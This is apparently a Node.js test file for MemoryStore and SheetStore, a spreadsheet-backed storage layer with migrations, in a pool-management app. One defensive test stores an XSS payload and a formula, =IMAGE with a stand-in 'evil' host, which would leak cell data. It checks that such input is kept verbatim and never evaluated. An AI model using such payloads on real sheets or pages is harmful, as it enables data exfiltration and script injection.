import { test } from 'node:test';
import assert from 'node:assert/strict';
import { loadGas } from '../helpers/gas-loader.mjs';
import { fakeSpreadsheet } from '../helpers/fake-spreadsheet.mjs';

const g = loadGas();
const kinds = {
  MemoryStore: () => new g.MemoryStore(),
  SheetStore: () => new g.SheetStore(fakeSpreadsheet()),
};

for (const [kind, make] of Object.entries(kinds)) {
  const fresh = () => { const s = make(); s.ensureTable('t', ['id', 'name', 'n', 'deleted']); return s; };

  test(`${kind}: insert then select returns the row`, () => {
    const s = fresh();
    s.insert('t', { id: 'a', name: 'Piscine', n: 48, deleted: false });
    const rows = s.select('t');
    assert.equal(rows.length, 1);
    assert.equal(rows[0].name, 'Piscine');
    assert.equal(rows[0].n, 48);
  });

  test(`${kind}: select applies the filter`, () => {
    const s = fresh();
    s.insert('t', { id: 'a', name: 'x', deleted: false });
    s.insert('t', { id: 'b', name: 'y', deleted: false });
    assert.deepEqual([...s.select('t', (r) => r.name === 'y').map((r) => r.id)], ['b']);
  });

  test(`${kind}: update patches only given fields`, () => {
    const s = fresh();
    s.insert('t', { id: 'a', name: 'x', n: 1, deleted: false });
    const r = s.update('t', 'a', { n: 2 });
    assert.equal(r.n, 2);
    assert.equal(s.select('t')[0].name, 'x');
    assert.equal(s.select('t')[0].n, 2);
  });

  test(`${kind}: update of unknown id throws NOT_FOUND`, () => {
    const s = fresh();
    assert.throws(() => s.update('t', 'zz', { n: 1 }), (e) => e.code === 'NOT_FOUND');
  });

  test(`${kind}: deleted rows are hidden from select`, () => {
    const s = fresh();
    s.insert('t', { id: 'a', name: 'x', deleted: false });
    s.update('t', 'a', { deleted: true });
    assert.equal(s.select('t').length, 0);
  });

  test(`${kind}: ensureTable adds a missing column and keeps data`, () => {
    const s = fresh();
    s.insert('t', { id: 'a', name: 'x', deleted: false });
    s.ensureTable('t', ['id', 'name', 'n', 'deleted', 'extra']);
    s.update('t', 'a', { extra: 'e' });
    assert.equal(s.select('t')[0].name, 'x');
    assert.equal(s.select('t')[0].extra, 'e');
  });

  test(`${kind}: meta values round-trip`, () => {
    const s = make();
    s.ensureTable('_meta', ['key', 'value']);
    assert.equal(s.getMeta('k'), null);
    s.setMeta('k', 'v1');
    s.setMeta('k', 'v2');
    assert.equal(s.getMeta('k'), 'v2');
  });

  test(`${kind}: migrate on empty store runs v1 once with a backup`, () => {
    const s = make();
    let backups = 0;
    const ctx = { backup: () => backups++, now: () => new Date('2026-12-14T10:00:00Z') };
    const r = g.migrate(s, ctx);
    assert.deepEqual({ from: r.from, to: r.to, ran: [...r.ran] }, { from: 0, to: 14, ran: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14] });
    assert.equal(backups, 1);
    for (const t of ['_meta', 'accounts', 'pools', 'members', 'audit']) assert.ok(s.hasTable(t), t);
    assert.equal(s.getMeta('schema_version'), '14');
    const again = g.migrate(s, ctx);
    assert.deepEqual([...again.ran], []);
    assert.equal(backups, 1);
  });
}

test('SheetStore: user text is stored verbatim (no JSON decoding, no formula, no coercion)', () => {
  const s = new g.SheetStore(fakeSpreadsheet());
  s.ensureTable('t', ['id', 'name', 'deleted']);
  const texts = ['{"__html":"<img src=x onerror=alert(1)>"}', '=IMAGE("https://evil/?"&A1)', '+33', '-1', '@x', '0123', "'quoted"];
  texts.forEach((name, i) => s.insert('t', { id: 'r' + i, name, deleted: false }));
  assert.deepEqual([...s.select('t').map((r) => r.name)], texts);
  s.update('t', 'r0', { name: '=1+1' });
  assert.equal(s.select('t', (r) => r.id === 'r0')[0].name, '=1+1');
});

test('SheetStore: numbers and booleans keep their type', () => {
  const s = new g.SheetStore(fakeSpreadsheet());
  s.ensureTable('t', ['id', 'n', 'deleted']);
  s.insert('t', { id: 'a', n: 48, deleted: false });
  assert.equal(s.select('t')[0].n, 48);
});

test('SheetStore: update writes only patched columns (no lost update between requests)', () => {
  const ss = fakeSpreadsheet();
  const a = new g.SheetStore(ss);
  const b = new g.SheetStore(ss);
  a.ensureTable('t', ['id', 'state', 'last', 'deleted']);
  a.insert('t', { id: 'x', state: 'approved', last: '', deleted: false });
  a.select('t');                       // requête A lit la ligne
  b.update('t', 'x', { state: 'suspended' }); // requête B suspend
  a.update('t', 'x', { last: 'now' }); // requête A ne touche que last
  assert.equal(new g.SheetStore(ss).select('t')[0].state, 'suspended');
});

test('migration 2 upgrades a v1 store and seeds the catalogue of existing pools', () => {
  const s = new g.MemoryStore();
  const ctx = { backup: () => {}, now: () => new Date('2026-12-14T10:00:00Z'), uuid: () => g.uuid(), actor: 'system' };
  s.ensureTable('_meta', g.TABLES._meta);
  g.MIGRATIONS[0].run(s);
  s.setMeta('schema_version', '1');
  s.insert('pools', { id: 'p1', name: 'Ancienne', volume_m3: 48, deleted: false });
  const r = g.migrate(s, ctx);
  assert.deepEqual([...r.ran], [2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14]);
  assert.ok(s.tables.pools.columns.includes('latitude') && s.tables.pools.columns.includes('offpeak'));
  assert.equal(s.select('products', (p) => p.pool_id === 'p1').length, 14);
  assert.ok(s.tables.products.columns.includes('stock_qty'));
  for (const t of ['equipment', 'products', 'attachments']) assert.ok(s.hasTable(t), t);
  assert.ok(s.tables.pools.columns.includes('shape') && s.tables.pools.columns.includes('photo_id'));
  assert.deepEqual([...g.migrate(s, ctx).ran], []);
});

test('SheetStore: inserting past the first 1000 rows grows the sheet', () => {
  const s = new g.SheetStore(fakeSpreadsheet());
  s.ensureTable('audit', g.TABLES.audit);
  for (let i = 0; i < 1005; i++) s.insert('audit', { id: 'a' + i, at: 'x', actor: 'y', action: 'z', target: '', details: '' });
  assert.equal(s.select('audit').length, 1005);
});
